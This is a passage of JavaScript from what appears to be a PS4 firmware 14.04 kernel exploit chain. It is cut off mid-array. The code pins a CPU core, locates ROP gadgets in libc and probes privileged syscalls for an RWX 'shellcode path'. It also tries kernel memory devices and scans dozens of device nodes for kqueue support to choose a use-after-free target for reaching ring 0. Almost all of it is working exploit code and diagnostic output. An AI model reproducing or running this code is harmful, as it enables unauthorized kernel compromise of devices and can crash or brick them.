      say("[21-pre] hen1404.bin bad magic 0x" + preflightHen[0].toString(16) + " -- kernel escape only");
      preflightHen = null;
    } else {
      say("[21-pre] hen1404.bin OK " + preflightHen.length + "b -- kernel ops starting");
    }
  }
  say("[17a] hen-block-done -- probe section starting");

  const missing = seedStubs();
  if (missing.length) {
    say("  no libkernel stub for syscall " + missing.join(",") + " -- stopping here");
    return false;
  }

  const pin = pinCore();
  if (!pin.ok) {
    say("  cpu pin failed (" + pin.note + ") -- refusing to go on.");
    say("  Unpinned, the free and the refill land in different per cpu buckets,");
    say("  the hole is filled by somebody else, and ring 0 continues on that");
    say("  stranger's stack pointer. That is a dead console, not a bad run.");
    return false;
  }
  say("  pinned to core " + pin.core + " of [" + pin.allowed + "]");
  say("[17b] pin-ok core=" + pin.core + " -- gadget scan starting");

  {
    const m0 = sc(S.mmap, 0, 0x4000, 3, 0x1002, -1, 0);
    if (m0.i32 !== -1 && sc(S.mprotect, v(m0.lo, m0.hi), 0x4000, 7).i32 === 0) {
      say("  this kernel is already open -- a run has succeeded on this boot.");
      say("  Not firing again; reboot the console for a fresh one.");
      return false;
    }
  }

  let lib = findLib("libSceLibcInternal.sprx");
  if (!lib.base) lib = findLibByShape();
  const libc = lib.base;
  if (!libc) { say("  " + (lib.note || "libc is not mapped")); return false; }

  const gad = {};
  for (const name in GADGETS) {
    const want = unhex(GADGETS[name][1]);
    const at = plus(libc, GADGETS[name][0]);
    if (!sameBytes(rdbuf(at, want.length), want)) {
      say("  gadget " + name + " is missing -- this is not the libc build we know");
      return false;
    }
    gad[name] = at;
  }

    // --- /proc kcore probe (14.04: /dev kqueue dead; test procfs kernel access) ---
  if (is1404 && RESEARCH) {
    const kcore_paths = ["/proc/kcore", "/proc/0/mem", "/proc/1/mem", "/proc/self/mem", "/proc/curproc/mem"];
    const readBuf = alloc(64);
    for (let _pi = 0; _pi < kcore_paths.length; _pi++) {
      const _p = kcore_paths[_pi];
      const _fd = sc(S.open, cstr(_p).at, 0).i32;
      if (_fd >= 0) {
        wipe(readBuf, 64);
        const _rv = sc(S.read, _fd, readBuf.at, 64).i32;
        let _hex = "";
        for (let _i = 0; _i < Math.min(_rv, 16) && _rv > 0; _i++)
          _hex += ("0" + readBuf.u8[_i].toString(16)).slice(-2);
        say("[kcore] " + _p + " open=YES fd=" + _fd + " read=" + _rv + " bytes=[" + _hex + "]");
        sc(S.close, _fd);
      } else {
        say("[kcore] " + _p + " open=NO e=" + host().errno());
      }
    }
  }

    // --- syscall surface probe (14.04: jitshm/blockpool/ipmimgr reachability) ---
    // Single-pass libkernel stub scan for all probe syscalls.
    // Hoists host().p outside the loop to avoid 655k host() calls.
    if (is1404 && RESEARCH) { try {
      const _sp = host().p;
      const _lk = host().libkernelBase;
      // Probe set: [syscall_number, label]
      const _probeNums = [533, 622, 629, 653, 547];
      const _probeStubs = {};
      if (_lk) {
        const _limit = 0x8000; // 32 KB; seedStubs covers ~10 KB; plenty of margin
        for (let _o = 0; _o < _limit; _o += 16) {
          const _q = _sp.read8(_lk.add32(_o));
          if ((_q.low & 0x00ffffff) !== 0xc0c748) continue;
          if ((_q.hi >>> 24) !== 0x49) continue;
          const _n = ((_q.low >>> 24) | ((_q.hi & 0x00ffffff) << 8)) >>> 0;
          for (let _pi = 0; _pi < _probeNums.length; _pi++) {
            if (_n === _probeNums[_pi] && !_probeStubs[_n]) {
              _probeStubs[_n] = _lk.add32(_o);
              STATE.stubs[_n] = _lk.add32(_o);
            }
          }
          // early exit once all probe stubs found
          let _fc = 0; for (let _pi = 0; _pi < _probeNums.length; _pi++) { if (_probeStubs[_probeNums[_pi]]) _fc++; }
          if (_fc === _probeNums.length) break;
        }
      }
      const _scanSummary = "[surf] stub-scan done: " + _probeNums.map(function(n){
        return n + "=" + (_probeStubs[n] ? "found" : "missing");
      }).join(" ");
      say(_scanSummary);
      STATE.surfLines = [_scanSummary];

      // jitshm_create(533): RWX allocator. fd>=0 means shellcode without UAF.
      if (_probeStubs[533]) { try {
        const _jname = cstr("jit0");
        let _jfd = host().callAddr(_probeStubs[533], [_jname.at, 0x10000, 0]).i32;
        const _jLine1 = "[surf] jitshm_create(533) name='jit0' fd=" + _jfd + " e=" + host().errno();
        say(_jLine1); if (STATE.surfLines) STATE.surfLines.push(_jLine1);
        if (_jfd < 0) {
          _jfd = host().callAddr(_probeStubs[533], [0, 0x10000, 0]).i32;
          const _jLine2 = "[surf] jitshm_create(533) name=NULL fd=" + _jfd + " e=" + host().errno();
          say(_jLine2); if (STATE.surfLines) STATE.surfLines.push(_jLine2);
        }
        if (_jfd >= 0) {
          const _jm = sc(S.mmap, 0, 0x10000, 7, 1, _jfd, 0);
          const _jLine3 = "[surf] jitshm mmap va=0x" + (_jm.lo >>> 0).toString(16) + " e=" + host().errno();
          say(_jLine3); if (STATE.surfLines) STATE.surfLines.push(_jLine3);
          sc(S.close, _jfd);
        }
      } catch(e) { say("[surf] jitshm ex: " + e.message); } }

      // ipmimgr_call(622): 44 panic sites, op=arg0 switch
      if (_probeStubs[622]) { try {
        const _r0 = host().callAddr(_probeStubs[622], [0, 0, 0, 0, 0]).i32;
        say("[surf] ipmimgr_call(622) op=0 ret=" + _r0 + " e=" + host().errno());
        const _r1 = host().callAddr(_probeStubs[622], [1, 0, 0, 0, 0]).i32;
        say("[surf] ipmimgr_call(622) op=1 ret=" + _r1 + " e=" + host().errno());
      } catch(e) { say("[surf] ipmimgr ex: " + e.message); } }

      // physhm_open(629): type=0xb triggers "wrong memory type" panic
      if (_probeStubs[629]) { try {
        const _pa = alloc(32); wipe(_pa, 32);
        _pa.dv.setUint32(0, 0xb, true);
        const _pr = host().callAddr(_probeStubs[629], [_pa.at, 0x10000, 0]).i32;
        say("[surf] physhm_open(629) type=0xb ret=" + _pr + " e=" + host().errno());
      } catch(e) { say("[surf] physhm ex: " + e.message); } }

      // blockpool_open(653): Sony DMEM pool, never swept
      if (_probeStubs[653]) { try {
        const _br = host().callAddr(_probeStubs[653], [0, 0, 0]).i32;
        say("[surf] blockpool_open(653) ret=" + _br + " e=" + host().errno());
      } catch(e) { say("[surf] blockpool ex: " + e.message); } }

      // query_memory_protection(547)
      if (_probeStubs[547]) { try {
        const _qr = host().callAddr(_probeStubs[547], [0, 0, 0, 0]).i32;
        say("[surf] query_memory_protection(547) ret=" + _qr + " e=" + host().errno());
      } catch(e) { say("[surf] vmquery ex: " + e.message); } }

    } catch(e) { say("[surf] probe exception: " + e.message); } }
    // --- direct PS4 syscall probe (bypass stub scan) ---
    // jitshm_create(533): name, size, flags — returns fd for RWX mapping
    if (is1404 && RESEARCH) { try {
      const _jname = cstr("jit0");
      let _dj = sc(533, _jname.at, 0x10000, 0).i32;
      say("[direct] sc(533) jitshm fd=" + _dj + " e=" + host().errno());
      if (_dj < 0) {
        _dj = sc(533, 0, 0x10000, 0).i32;
        say("[direct] sc(533) jitshm(null) fd=" + _dj + " e=" + host().errno());
      }
      if (_dj >= 0) {
        const _jmm = sc(S.mmap, 0, 0x10000, 7, 1, _dj, 0); // PROT_RWX MAP_SHARED
        const _jva = _jmm.lo >>> 0;
        say("[direct] jitshm mmap va=0x"+_jva.toString(16)+" e="+host().errno());
        if (_jva !== 0xffffffff) {
          say("[direct] *** RWX MAPPED — jit shellcode path open");
        }
        sc(S.close, _dj);
      }
    } catch(e) { say("[direct] jitshm ex: " + e.message); } }

    // physhm_open(629): struct{type:u32,...}, size, flags
    if (is1404 && RESEARCH) { try {
      for (let _pt = 0; _pt <= 2; _pt++) {
        const _pa = alloc(32); wipe(_pa, 32);
        _pa.dv.setUint32(0, _pt, true);
        const _pfd = sc(629, _pa.at, 0x10000, 0).i32;
        say("[direct] sc(629) physhm type=" + _pt + " fd=" + _pfd + " e=" + host().errno());
        if (_pfd >= 0) { sc(S.close, _pfd); break; }
        if (host().errno() !== 22 && host().errno() !== 1) break; // stop on unexpected errno
      }
    } catch(e) { say("[direct] physhm ex: " + e.message); } }

    // blockpool_open(653)
    if (is1404 && RESEARCH) { try {
      const _bfd = sc(653, 0, 0, 0).i32;
      say("[direct] sc(653) blockpool fd=" + _bfd + " e=" + host().errno());
      if (_bfd >= 0) sc(S.close, _bfd);
    } catch(e) { say("[direct] blockpool ex: " + e.message); } }

    // ipmimgr_call(622): op, a, b, c, d
    if (is1404 && RESEARCH) { try {
      const _imr = sc(622, 0, 0, 0, 0, 0).i32;
      say("[direct] sc(622) ipmimgr op=0 rv=" + _imr + " e=" + host().errno());
    } catch(e) { say("[direct] ipmimgr ex: " + e.message); } }

    // Extended libkernel stub scan: 256 KB, no byte-7 filter
    // The 0x49 byte-7 check may be wrong for 14.04's libkernel layout.
    if (is1404 && RESEARCH) { try {
      const _sp2 = host().p;
      const _lk2 = host().libkernelBase;
      if (_lk2) {
        const _ext_limit = 0x40000; // 256 KB
        const _ext_probes = [533, 622, 629, 653, 654, 655, 656, 657, 547, 658, 659, 660, 661, 662, 663, 664, 665, 666, 667, 668, 669, 670];
        const _extFound = {};
        for (let _o = 0; _o < _ext_limit; _o += 4) {
          const _q = _sp2.read8(_lk2.add32(_o));
          if ((_q.low & 0x00ffffff) !== 0xc0c748) continue;
          const _n = ((_q.low >>> 24) | ((_q.hi & 0x00ffffff) << 8)) >>> 0;
          if (_n >= 400 && _n <= 700) { // plausible PS4 syscall range
            for (let _pi = 0; _pi < _ext_probes.length; _pi++) {
              if (_n === _ext_probes[_pi] && !_extFound[_n]) {
                _extFound[_n] = _o;
              }
            }
          }
        }
        say("[surf] ext-scan 256k: " + _ext_probes.map(function(n){
          return n + "=" + (_extFound[n] !== undefined ? "0x"+_extFound[n].toString(16) : "missing");
        }).join(" "));
        // also dump the byte-7 value for each found stub so we can fix the pattern
        for (let _pi = 0; _pi < _ext_probes.length; _pi++) {
          const _n2 = _ext_probes[_pi];
          if (_extFound[_n2] !== undefined) {
            const _q2 = _sp2.read8(_lk2.add32(_extFound[_n2]));
            const _b7 = (_q2.hi >>> 24) & 0xff;
            say("[surf] stub "+_n2+" byte7=0x"+_b7.toString(16));
          }
        }
        // ext-scan: call each found stub and push results to STATE.surfLines
        // so they appear in surf-recap at the bottom regardless of scroll position
        if (STATE.surfLines === undefined) STATE.surfLines = [];
        const _extSummary = "[surf-ext] stubs: " + _ext_probes.map(function(n){
          return n + "=" + (_extFound[n] !== undefined ? "0x"+_extFound[n].toString(16) : "missing");
        }).join(" ");
        say(_extSummary); STATE.surfLines.push(_extSummary);

        // 533 jitshm_create — RWX allocator; fd>=0 means shellcode without UAF
        if (_extFound[533] !== undefined) { try {
          const _jsa = _lk2.add32(_extFound[533]);
          const _jname = cstr("jit0");
          let _jsfd = host().callAddr(_jsa, [_jname.at, 0x10000, 0]).i32;
          const _jsl1 = "[surf-ext] jitshm(533) name=jit0 fd=" + _jsfd + " e=" + host().errno();
          say(_jsl1); STATE.surfLines.push(_jsl1);
          if (_jsfd < 0) {
            _jsfd = host().callAddr(_jsa, [0, 0x10000, 0]).i32;
            const _jsl2 = "[surf-ext] jitshm(533) name=null fd=" + _jsfd + " e=" + host().errno();
            say(_jsl2); STATE.surfLines.push(_jsl2);
          }
          if (_jsfd >= 0) {
            const _jmm = sc(S.mmap, 0, 0x10000, 7, 1, _jsfd, 0);
            const _jva = _jmm.lo >>> 0;
            const _jsl3 = "[surf-ext] jitshm mmap va=0x" + _jva.toString(16) + " e=" + host().errno();
            say(_jsl3); STATE.surfLines.push(_jsl3);
            if (_jva !== 0xffffffff) {
              const _jsl4 = "[surf-ext] *** RWX PAGE va=0x" + _jva.toString(16) + " — shellcode path OPEN";
              say(_jsl4); STATE.surfLines.push(_jsl4);
            }
            sc(S.close, _jsfd);
          }
        } catch(_jse) {
          const _jsl = "[surf-ext] jitshm ex: " + _jse.message;
          say(_jsl); STATE.surfLines.push(_jsl);
        } }

        // 622 ipmimgr_call — 44 panic sites, op=arg0
        if (_extFound[622] !== undefined) { try {
          const _imsa = _lk2.add32(_extFound[622]);
          const _imr = host().callAddr(_imsa, [0, 0, 0, 0, 0]).i32;
          const _iml = "[surf-ext] ipmimgr(622) op=0 rv=" + _imr + " e=" + host().errno();
          say(_iml); STATE.surfLines.push(_iml);
        } catch(_ime) { say("[surf-ext] ipmimgr ex: " + _ime.message); } }

        // 629 physhm_open — type=0xb triggers wrong-mem-type panic
        if (_extFound[629] !== undefined) { try {
          const _phsa = _lk2.add32(_extFound[629]);
          const _ppa = alloc(32); wipe(_ppa, 32);
          _ppa.dv.setUint32(0, 0xb, true);
          const _ppr = host().callAddr(_phsa, [_ppa.at, 0x10000, 0]).i32;
          const _ppl = "[surf-ext] physhm(629) type=0xb rv=" + _ppr + " e=" + host().errno();
          say(_ppl); STATE.surfLines.push(_ppl);
        } catch(_ppe) { say("[surf-ext] physhm ex: " + _ppe.message); } }

        // 653-657 blockpool: confirmed dead run15 -- pool empty, sc656=EPERM. stubs only.
        if (_extFound[653] !== undefined) {
          if (_extFound[654] !== undefined) STATE.stubs[654] = _lk2.add32(_extFound[654]);
          if (_extFound[655] !== undefined) STATE.stubs[655] = _lk2.add32(_extFound[655]);
          if (_extFound[656] !== undefined) STATE.stubs[656] = _lk2.add32(_extFound[656]);
          if (_extFound[657] !== undefined) STATE.stubs[657] = _lk2.add32(_extFound[657]);
        }

        // --- run16: blockpool variants 658-670, physhm fix, vmquery fix, /dev/mem ---

        // A) blockpool variant syscall scan (move/protect/recreate found in kdump strings)
        const _bp653 = STATE.stubs[653] || (_extFound[653] !== undefined ? _lk2.add32(_extFound[653]) : null);
        if (_bp653) { try {
          const _bp16open = _bp653;
          const _bp16names = {658:'bpmove',659:'bpprotect',660:'bptprot',661:'bprecreate',
                              662:'bp662',663:'bp663',664:'bp664',665:'bp665',666:'bp666',
                              667:'bp667',668:'bp668',669:'bp669',670:'bp670'};
          const _bp16list = [658,659,660,661,662,663,664,665,666,667,668,669,670];
          for (const _scn of _bp16list) {
            if (_extFound[_scn] === undefined) continue;
            STATE.stubs[_scn] = _lk2.add32(_extFound[_scn]);
            const _nm = _bp16names[_scn] || ('sc'+_scn);
            STATE.surfLines.push("[bp16] stub found: " + _nm + "(" + _scn + ") off=0x" + _extFound[_scn].toString(16));
            const _bfd = host().callAddr(_bp16open, [0, 0, 0]).i32;
            if (_bfd < 0) { STATE.surfLines.push("[bp16] open fail for " + _nm); continue; }
            const _br = sc(_scn, _bfd, 0x1000, 0x10000003|0, 0).i32;
            STATE.surfLines.push("[bp16] " + _nm + " rv=" + _br + " e=" + host().errno());
            sc(S.close, _bfd);
          }
        } catch(_e16) { STATE.surfLines.push("[bp16] ex: " + _e16.message); } }

        // B) physhm(629) run16 fix
        // prev: struct-based (ptr, 0x200000, 0) types 0-3 all EINVAL
        // try: 1-arg (direct type int), 2-arg (type, size), struct with size in struct[8]
        const _phsa3 = STATE.stubs[629] || (_extFound[629] !== undefined ? _lk2.add32(_extFound[629]) : null);
        if (_phsa3) { try {
          // B1: 1-arg: physhm(type) — maybe wrapper takes just type
          let _ph16ok = false;
          for (let _t1 = 0; _t1 <= 7 && !_ph16ok; _t1++) {
            const _r1 = host().callAddr(_phsa3, [_t1]).i32;
            const _e1 = host().errno();
            STATE.surfLines.push("[ph16] 1arg t=" + _t1 + " rv=" + _r1 + " e=" + _e1);
            if (_r1 >= 0) { sc(S.close, _r1); _ph16ok = true; }
          }
          // B2: 2-arg: physhm(type, size)
          if (!_ph16ok) {
            for (const _tp2 of [0, 1, 2, 3]) {
              for (const _sz2 of [0x1000, 0x200000]) {
                const _r2 = host().callAddr(_phsa3, [_tp2, _sz2]).i32;
                const _e2 = host().errno();
                STATE.surfLines.push("[ph16] 2arg t=" + _tp2 + " sz=0x" + _sz2.toString(16) + " rv=" + _r2 + " e=" + _e2);
                if (_r2 >= 0) { sc(S.close, _r2); _ph16ok = true; break; }
              }
              if (_ph16ok) break;
            }
          }
          // B3: struct with size field populated at offset 8 (maybe: {type, pad, phys_off, size})
          if (!_ph16ok) {
            for (let _tp3 = 0; _tp3 <= 3 && !_ph16ok; _tp3++) {
              const _sp3 = alloc(32); wipe(_sp3, 32);
              _sp3.dv.setUint32(0, _tp3, true);    // type
              _sp3.dv.setUint32(4, 0, true);        // pad
              // offset 8 = phys_offset (leave 0), offset 16 = size lo-word
              _sp3.dv.setUint32(16, 0x200000, true);
              const _r3 = host().callAddr(_phsa3, [_sp3.at, 0x200000, 0]).i32;
              const _e3 = host().errno();
              STATE.surfLines.push("[ph16] struct3 t=" + _tp3 + " rv=" + _r3 + " e=" + _e3);
              if (_r3 >= 0) { sc(S.close, _r3); _ph16ok = true; }
            }
          }
        } catch(_e629) { STATE.surfLines.push("[ph16] physhm ex: " + _e629.message); } }

        // C) vmquery(547) run16 fix
        // PS4 sceKernelVirtualQuery(addr, flags, &SceKernelVirtualQueryInfo, infoSize)
        // SceKernelVirtualQueryInfo: 3×ptr(24) + 6×u32(24) + name[32] = ~0x54, padded 0x58
        // prev: passed flags=0x1000 (should be 0), infoSize=0 (should be struct size)
        const _vqsa3 = STATE.stubs[547] || (_extFound[547] !== undefined ? _lk2.add32(_extFound[547]) : null);
        if (_vqsa3) { try {
          let _vq16ok = false;
          for (const _vsz of [0x50, 0x54, 0x58, 0x60]) {
            const _vb = alloc(_vsz + 8); wipe(_vb, _vsz + 8);
            // (addr, flags=0, &info, infoSize)
            const _vr = host().callAddr(_vqsa3, [_lk2, 0, _vb.at, _vsz]).i32;
            const _ve = host().errno();
            STATE.surfLines.push("[vq16] sz=0x" + _vsz.toString(16) + " rv=" + _vr + " e=" + _ve);
            if (_vr === 0) {
              _vq16ok = true;
              // dump raw struct as hex u32s
              const _hx = [];
              for (let _bi = 0; _bi < _vsz; _bi += 4) {
                _hx.push(_vb.dv.getUint32(_bi, true).toString(16).padStart(8,'0'));
              }
              STATE.surfLines.push("[vq16] data: " + _hx.join(' '));
              // also try querying a stack/heap addr (host().p.addr or 0x1000000)
              const _vb2 = alloc(_vsz + 8); wipe(_vb2, _vsz + 8);
              const _vr2 = host().callAddr(_vqsa3, [0x1000000, 0, _vb2.at, _vsz]).i32;
              STATE.surfLines.push("[vq16] heapQ rv=" + _vr2 + " e=" + host().errno());
              if (_vr2 === 0) {
                const _hx2 = [];
                for (let _bi2 = 0; _bi2 < _vsz; _bi2 += 4) {
                  _hx2.push(_vb2.dv.getUint32(_bi2, true).toString(16).padStart(8,'0'));
                }
                STATE.surfLines.push("[vq16] heap: " + _hx2.join(' '));
              }
              break;
            }
          }
          if (!_vq16ok) STATE.surfLines.push("[vq16] all sizes EINVAL");
        } catch(_e547) { STATE.surfLines.push("[vq16] vmq ex: " + _e547.message); } }

        // D) /dev/mem + /dev/kmem — physical/kernel memory devices
        { try {
          const _devlist = ["/dev/mem", "/dev/kmem"];
          for (const _dn of _devlist) {
            const _dc = cstr(_dn);
            const _df = sc(S.open, _dc.at, 0).i32;
            const _de = host().errno();
            STATE.surfLines.push("[dev16] open(" + _dn + ") fd=" + _df + " e=" + _de);
            if (_df >= 0) sc(S.close, _df);
          }
        } catch(_ede) { STATE.surfLines.push("[dev16] dev ex: " + _ede.message); } }

      }
    } catch(e) { say("[direct] ext-scan ex: " + e.message); } }


  if (is1404 && !RESEARCH)
    say("[17c] research probes skipped (run mode) -- entering apm-preflight");
  else
    say("[17c] surf-probes-done -- entering apm-preflight");
  // --- APM pre-flight probe ---
  {
    const cloneFd0 = sc(S.open, cstr("/dev/dipsw").at, 0).i32;
    const cloneFd1 = cloneFd0 < 0 ? sc(S.open, cstr("/dev/dipsw").at, 2).i32 : cloneFd0;
    const cloneOk  = cloneFd1 >= 0;
    if (cloneOk) sc(S.close, cloneFd1);
    // dipsw has no numbered unit nodes; count how many times we can open the base path
    let multiCount = 0;
    const multiTemps2 = [];
    for (let u = 0; u < 4; u++) {
      const fd = sc(S.open, cstr("/dev/dipsw").at, 0).i32;
      if (fd >= 0) { multiCount++; multiTemps2.push(fd); } else break;
    }
    for (let i = 0; i < multiTemps2.length; i++) sc(S.close, multiTemps2[i]);
    // kqueue probe: does dipsw actually support EVFILT_READ?
    let kqOk = false;
    if (cloneOk) {
      const probeFd = sc(S.open, cstr("/dev/dipsw").at, 0).i32;
      if (probeFd >= 0) {
        const probeQ = sc(S.kqueue).i32;
        if (probeQ >= 0) {
          const kev = alloc(32);
          kev.dv.setUint32(0, probeFd >>> 0, true);
          kev.dv.setUint32(4, 0, true);
          kev.dv.setUint16(8, 0xFFFF, true);       // EVFILT_READ
          kev.dv.setUint16(10, 0x0001, true);       // EV_ADD
          kev.dv.setUint32(12, 0, true);
          kev.u8.fill(0, 16, 32);
          const armRv = sc(S.kevent, probeQ, kev.at, 1, 0, 0, 0).i32;
          kqOk = (armRv === 0);
          say("[preflight] dipsw kqueue EVFILT_READ: " + (kqOk ? "ok" : "FAILED rv=" + armRv + " errno=" + host().errno()));
          sc(S.close, probeQ);
        }
        sc(S.close, probeFd);
      }
    }
    // when dipsw kqueue works, use it as the device (14.02 path)
    if (kqOk && !_kqDevice) {
      _kqDevice = "/dev/dipsw";
      say("[preflight] dipsw kqfilter works — selecting as UAF device");
    }

    // if dipsw doesn't support kqueue, run expanded probe
    if (!kqOk) {
      say("[preflight] dipsw has no kqueue support — running expanded probe ...");

      // helper: test a fd against a kqueue filter, returns 0 on success
      const kqTest = function (fd, filt) {
        const tq = sc(S.kqueue).i32;
        if (tq < 0) return -99;
        const te = alloc(32);
        te.dv.setUint32(0, fd >>> 0, true);
        te.dv.setUint32(4, 0, true);
        te.dv.setUint16(8, filt & 0xFFFF, true);  // EVFILT
        te.dv.setUint16(10, 0x0001, true);         // EV_ADD
        te.dv.setUint32(12, 0, true);
        te.u8.fill(0, 16, 32);
        const rv = sc(S.kevent, tq, te.at, 1, 0, 0, 0).i32;
        sc(S.close, tq);
        return rv;
      };

      // --- 1. test pipe ---
      {
        const pbuf = alloc(8);
        const prv = sc(S.pipe, pbuf.at).i32;
        if (prv === 0) {
          const prd = pbuf.dv.getInt32(0, true);
          const pwr = pbuf.dv.getInt32(4, true);
          const rdRv = kqTest(prd, 0xFFFF);   // EVFILT_READ
          const wrRv = kqTest(pwr, 0xFFFE);   // EVFILT_WRITE
          say("[kq-probe] pipe read-end kqueue READ=" + (rdRv === 0 ? "OK" : "FAIL rv=" + rdRv)
              + "  write-end WRITE=" + (wrRv === 0 ? "OK" : "FAIL rv=" + wrRv));
          sc(S.close, prd); sc(S.close, pwr);
        } else {
          say("[kq-probe] pipe() FAILED rv=" + prv + " errno=" + host().errno());
        }
      }

      // --- 2. test socket ---
      {
        const sfd = sc(S.socket, 2, 2, 0).i32;  // AF_INET, SOCK_DGRAM
        if (sfd >= 0) {
          const srdRv = kqTest(sfd, 0xFFFF);
          const swrRv = kqTest(sfd, 0xFFFE);
          say("[kq-probe] socket(UDP) READ=" + (srdRv === 0 ? "OK" : "FAIL rv=" + srdRv)
              + "  WRITE=" + (swrRv === 0 ? "OK" : "FAIL rv=" + swrRv));
          sc(S.close, sfd);
        }
        const tfd = sc(S.socket, 2, 1, 0).i32;  // AF_INET, SOCK_STREAM
        if (tfd >= 0) {
          const trdRv = kqTest(tfd, 0xFFFF);
          const twrRv = kqTest(tfd, 0xFFFE);
          say("[kq-probe] socket(TCP) READ=" + (trdRv === 0 ? "OK" : "FAIL rv=" + trdRv)
              + "  WRITE=" + (twrRv === 0 ? "OK" : "FAIL rv=" + twrRv));
          sc(S.close, tfd);
        }
      }

      // --- 3. test socketpair ---
      {
        const spbuf = alloc(8);
        const sprv = sc(S.socketpair, 1, 1, 0, spbuf.at).i32;  // AF_UNIX, SOCK_STREAM
        if (sprv === 0) {
          const sp0 = spbuf.dv.getInt32(0, true);
          const sp1 = spbuf.dv.getInt32(4, true);
          const sp0r = kqTest(sp0, 0xFFFF);
          const sp0w = kqTest(sp0, 0xFFFE);
          say("[kq-probe] socketpair(UNIX) fd0 READ=" + (sp0r === 0 ? "OK" : "FAIL")
              + " WRITE=" + (sp0w === 0 ? "OK" : "FAIL"));
          sc(S.close, sp0); sc(S.close, sp1);
        } else {
          say("[kq-probe] socketpair() FAILED rv=" + sprv + " errno=" + host().errno());
        }
      }

      // --- 4. expanded device scan with both EVFILT_READ and EVFILT_WRITE ---
      const kqCandidates = [
        // 14.04 cdevsw scan: renamed dipsw successor — top priority
        "/dev/dipsw_dev",
        // original candidates
        "/dev/apm", "/dev/notification0", "/dev/notification1",
        "/dev/random", "/dev/urandom", "/dev/null", "/dev/zero", "/dev/rng",
        "/dev/crypto", "/dev/dce", "/dev/hdmi", "/dev/camera",
        "/dev/dmem0", "/dev/dmem1", "/dev/dmem2", "/dev/gc",
        "/dev/ajm", "/dev/av_control", "/dev/icc_power", "/dev/icc_configuration",
        "/dev/sbl_srv", "/dev/mbus_kmod", "/dev/console", "/dev/tty",
        "/dev/ptmx", "/dev/bpf", "/dev/bpf0",
        "/dev/hmd_cmd", "/dev/hmd_snsr", "/dev/uart_icc",
        "/dev/nvhost-ctrl", "/dev/syscon", "/dev/acpi",
        "/dev/pfskey", "/dev/srtc", "/dev/bluetooth",
        "/dev/notification_server", "/dev/aout0", "/dev/aout1",
        "/dev/mixer0", "/dev/dsp0", "/dev/cd0",
        // cdevsw audit (14.04 kernel — custom kqfilter)
        "/dev/zlib", "/dev/luke", "/dev/bt", "/dev/mbus",
        "/dev/mbus_av", "/dev/ctrlp", "/dev/auditpipe",
        "/dev/evtr", "/dev/mpath", "/dev/cayman",
        // 14.04 cdevsw scan: additional devices with kqfilter confirmed in dump
        "/dev/notification", "/dev/eventlog", "/dev/sdk_eventlog",
        "/dev/icc_thermal", "/dev/icc_indicator", "/dev/icc_fan",
        "/dev/icc_device_power", "/dev/icc_sc_config",
        "/dev/devact", "/dev/gbase", "/dev/dbggc",
        "/dev/pltauth0", "/dev/pltauth1", "/dev/driveauth",
        "/dev/npdrm", "/dev/authmgr", "/dev/vtrm",
        "/dev/idata", "/dev/dngl", "/dev/qafutkn",
        "/dev/lvp_config", "/dev/rnps", "/dev/ctrlp_sync",
        "/dev/sshot", "/dev/pfsctldev", "/dev/gsched_is", "/dev/diag",
        "/dev/uvd", "/dev/vce", "/dev/scanin", "/dev/spk",
        "/dev/lvd", "/dev/bd_sched", "/dev/hid",
        "/dev/pup_update", "/dev/s3da", "/dev/bluetooth_hid",
        "/dev/devstat",
      ];
      // The reference chain arms the knote on a *unit* node (/dev/apmN), not the
      // cloning base. On 14.04 the base /dev/dipsw rejects EVFILT_READ, so test
      // the numbered units too before falling back to the socket+dup path.
      for (let _u = 0; _u < 16; _u++) kqCandidates.push("/dev/dipsw" + _u);
      for (let _u = 0; _u < 16; _u++) kqCandidates.push("/dev/apm" + _u);
      let _kqNoOpen = 0, _kqNoFilter = 0;
      for (let ci = 0; ci < kqCandidates.length; ci++) {
        const cpath = kqCandidates[ci];
        const cfd = sc(S.open, cstr(cpath).at, 0).i32;
        const cfd2 = cfd < 0 ? sc(S.open, cstr(cpath).at, 2).i32 : cfd;
        if (cfd2 < 0) { _kqNoOpen++; continue; }
        const rr = kqTest(cfd2, 0xFFFF);  // EVFILT_READ
        const wr = kqTest(cfd2, 0xFFFE);  // EVFILT_WRITE
        const tag = (rr === 0 ? "RD=OK" : "RD=NO") + " " + (wr === 0 ? "WR=OK" : "WR=NO");
        if (rr === 0 || wr === 0) {
          // found one — also test multi-open
          const extras = [];
          for (let mi = 0; mi < 4; mi++) {
            const mfd = sc(S.open, cstr(cpath).at, 0).i32;
            if (mfd >= 0) extras.push(mfd); else break;
          }
          say("[kq-probe] " + cpath + " " + tag + " multi=" + (extras.length + 1) + " *** HIT ***");
          for (let mi = 0; mi < extras.length; mi++) sc(S.close, extras[mi]);
          // store first device with kqfilter + multi-open for use in take()
          if (!_kqDevice && (rr === 0 || wr === 0) && extras.length >= 1) {
            _kqDevice = cpath;
            say("[kq-probe] >>> selected " + cpath + " as UAF device filt=" + (rr === 0 ? "RD" : "WR") + " (kqfilter + multi-open)");
          }
        } else {
          say("[kq-probe] " + cpath + " open=YES kqfail RD=" + rr + " WR=" + wr);
          _kqNoFilter++;
        }
        sc(S.close, cfd2);
      }
      say("[kq-probe] scan done: " + kqCandidates.length + " candidates, " + _kqNoOpen + " open=NO, " + _kqNoFilter + " open+kqfail");
    }

    say("[preflight] dipsw clone=" + (cloneOk ? "ok" : ("REFUSED errno=" + host().errno()))
        + " rdwr=" + (cloneFd0 < 0 && cloneFd1 >= 0 ? "needed" : "not-needed")
        + " multi-open=" + multiCount + "/4"
        + " kqueue=" + (kqOk ? "ok" : "UNSUPPORTED")
        + (_kqDevice ? " alt-device=" + _kqDevice : ""));
    if (!cloneOk) {
      say("[preflight] /dev/dipsw refused -- running device probe to find alternative UAF source");
      // probe candidate clone devices: anything openable here could replace APM
      const probes = [
        "/dev/dipsw",
        "/dev/dipsw_dev",
        "/dev/crypto",
        "/dev/nvhost-ctrl",
        "/dev/gc",
        "/dev/hmd_cmd",
        "/dev/hmd_snsr",
        "/dev/icc_power",
        "/dev/icc_configuration",
        "/dev/uart_icc",
        "/dev/sbl_srv",
        "/dev/dmem0",
        "/dev/dmem1",
        "/dev/dmem2",
        "/dev/null",
        "/dev/zero",
        "/dev/random",
        "/dev/urandom",
        "/dev/console",
        "/dev/dce",
        "/dev/hdmi",
        "/dev/camera",
        "/dev/syscon",
        "/dev/acpi",
        "/dev/pfskey",
        "/dev/rng",
        "/dev/srtc",
        "/dev/notification_server",
        "/dev/bluetooth",
        // cdevsw audit (14.04 custom kqfilter)
        "/dev/zlib", "/dev/luke", "/dev/bt", "/dev/mbus",
        "/dev/mbus_av", "/dev/ctrlp", "/dev/auditpipe",
        "/dev/evtr", "/dev/mpath", "/dev/cayman",
      ];
